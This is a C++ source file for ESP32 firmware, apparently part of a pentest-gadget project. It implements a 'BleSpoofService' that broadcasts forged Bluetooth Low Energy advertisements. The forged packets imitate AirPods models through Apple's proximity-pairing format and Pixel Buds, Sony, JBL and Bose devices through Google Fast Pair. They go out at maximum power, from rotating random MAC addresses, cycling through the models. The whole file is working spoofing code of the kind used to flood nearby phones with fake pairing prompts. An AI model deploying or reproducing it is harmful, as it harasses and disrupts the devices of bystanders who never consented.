#include "BleSpoofService.hpp"
#include <Arduino.h>
#include <NimBLEDevice.h>
#include <esp_system.h>
#include <nimble/nimble/host/include/host/ble_hs_id.h>

namespace krax {

namespace {

struct AppleModel {
    uint16_t id;
    const char* name;
};

constexpr AppleModel kAppleModels[] = {
    {0x0E20, "AirPods Pro"},
    {0x1420, "AirPods Pro 2"},
    {0x0F20, "AirPods 2"},
    {0x1320, "AirPods 3"},
    {0x0A20, "AirPods Max"},
};
constexpr size_t kAppleModelCount = sizeof(kAppleModels) / sizeof(kAppleModels[0]);

struct FastPairModel {
    uint8_t id[3];
    const char* name;
};

constexpr FastPairModel kFastPairModels[] = {
    {{0x92, 0xBB, 0xBD}, "Pixel Buds Pro"},
    {{0x2D, 0x7A, 0x23}, "WF-1000XM4"},
    {{0xF5, 0x24, 0x94}, "JBL Flip 6"},
    {{0x00, 0x01, 0xF0}, "Bose QC35 II"},
    {{0x00, 0x00, 0x06}, "Pixel Buds"},
};
constexpr size_t kFastPairModelCount = sizeof(kFastPairModels) / sizeof(kFastPairModels[0]);

NimBLEAdvertising* s_adv = nullptr;
bool s_bleReady = false;

void buildApplePayload(uint8_t* out, size_t& outLen, uint8_t batteryPct, uint16_t modelId, uint8_t lidCnt) {
    size_t i = 0;
    out[i++] = 0x1E;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = 0x07;
    out[i++] = 0x19;
    out[i++] = 0x07;
    out[i++] = static_cast<uint8_t>(modelId >> 8);
    out[i++] = static_cast<uint8_t>(modelId & 0xFF);
    out[i++] = 0x75;
    uint8_t nibble = static_cast<uint8_t>((static_cast<uint16_t>(batteryPct) + 5u) / 10u);
    if (nibble > 10u) nibble = 10u;
    out[i++] = static_cast<uint8_t>((nibble << 4) | nibble);
    out[i++] = static_cast<uint8_t>(0x10u | nibble);
    out[i++] = static_cast<uint8_t>(lidCnt & 0x0Fu);
    out[i++] = 0x00;
    out[i++] = 0x00;
    esp_fill_random(&out[i], 16);
    i += 16;
    outLen = i;
}

void buildAndroidPayload(uint8_t* out, size_t& outLen, const FastPairModel& model) {
    size_t i = 0;
    out[i++] = 0x02; out[i++] = 0x01; out[i++] = 0x06;
    out[i++] = 0x06; out[i++] = 0x16;
    out[i++] = 0x2C; out[i++] = 0xFE;
    out[i++] = model.id[0];
    out[i++] = model.id[1];
    out[i++] = model.id[2];
    out[i++] = 0x02; out[i++] = 0x0A; out[i++] = 0xF4;
    outLen = i;
}

void rotateBleMac() {
    ble_addr_t rnd{};
    if (ble_hs_id_gen_rnd(0, &rnd) == 0) {
        ble_hs_id_set_rnd(rnd.val);
    }
}

const FastPairModel& pickFastPair(uint8_t androidModel, uint8_t rotIdx) {
    if (androidModel >= 1 && androidModel <= kFastPairModelCount) {
        return kFastPairModels[androidModel - 1];
    }
    return kFastPairModels[rotIdx % kFastPairModelCount];
}

} // namespace

uint8_t BleSpoofService::androidModelCount() {
    return static_cast<uint8_t>(kFastPairModelCount);
}

const char* BleSpoofService::androidModelLabel(uint8_t androidModel) const {
    if (androidModel == 0) return "Auto Cycle";
    if (androidModel <= kFastPairModelCount) return kFastPairModels[androidModel - 1].name;
    return "Auto Cycle";
}

const char* BleSpoofService::activeModelName(BleSpoofProfile profile, uint8_t androidModel) const {
    if (profile == BleSpoofProfile::Apple) {
        return kAppleModels[modelIdx_ % kAppleModelCount].name;
    }
    return pickFastPair(androidModel, modelIdx_).name;
}

bool BleSpoofService::start(BleSpoofProfile profile, uint8_t batteryPct, uint8_t androidModel) {
    if (!s_bleReady) {
        NimBLEDevice::init("");
        NimBLEDevice::setPower(ESP_PWR_LVL_P9);
        NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
        s_bleReady = true;
    }
    active_ = true;
    ticks_ = 1;
    modelIdx_ = 0;
    if (!apply(profile, batteryPct, androidModel)) {
        stop();
        return false;
    }
    return true;
}

void BleSpoofService::stop() {
    if (!s_bleReady) {
        active_ = false;
        return;
    }
    if (s_adv) s_adv->stop();
    if (auto* srv = NimBLEDevice::getServer()) {
        const auto peers = srv->getPeerDevices();
        for (uint16_t handle : peers) {
            srv->disconnect(handle);
        }
    }
    NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_PUBLIC);
    NimBLEDevice::deinit(true);
    s_adv = nullptr;
    s_bleReady = false;
    active_ = false;
}

bool BleSpoofService::isRunning() const {
    return active_;
}

bool BleSpoofService::apply(BleSpoofProfile profile, uint8_t batteryPct, uint8_t androidModel) {
    if (!s_bleReady) return false;
    if (!s_adv) s_adv = NimBLEDevice::getAdvertising();
    if (!s_adv) return false;

    if (s_adv->isAdvertising()) s_adv->stop();
    rotateBleMac();

    uint8_t payload[31];
    size_t len = 0;
    NimBLEAdvertisementData advData;

    s_adv->setMinInterval(0x20);
    s_adv->setMaxInterval(0x40);

    if (profile == BleSpoofProfile::Apple) {
        const auto& model = kAppleModels[modelIdx_ % kAppleModelCount];
        buildApplePayload(payload, len, batteryPct, model.id, static_cast<uint8_t>(ticks_));
        advData.addData(reinterpret_cast<char*>(payload), len);
        s_adv->setScanResponse(false);
        s_adv->setAdvertisementType(BLE_GAP_CONN_MODE_NON);
        s_adv->setAdvertisementData(advData);
    } else {
        const auto& model = pickFastPair(androidModel, modelIdx_);
        buildAndroidPayload(payload, len, model);
        advData.addData(reinterpret_cast<char*>(payload), len);
        NimBLEAdvertisementData scanRsp;
        scanRsp.setName(model.name);
        s_adv->setScanResponse(true);
        s_adv->setAdvertisementType(BLE_GAP_CONN_MODE_UND);
        s_adv->setAdvertisementData(advData);
        s_adv->setScanResponseData(scanRsp);
    }

    return s_adv->start();
}

bool BleSpoofService::rotate(BleSpoofProfile profile, uint8_t batteryPct, uint8_t androidModel) {
    if (!active_) return false;
    ++ticks_;
    ++modelIdx_;
    return apply(profile, batteryPct, androidModel);
}

} // namespace krax
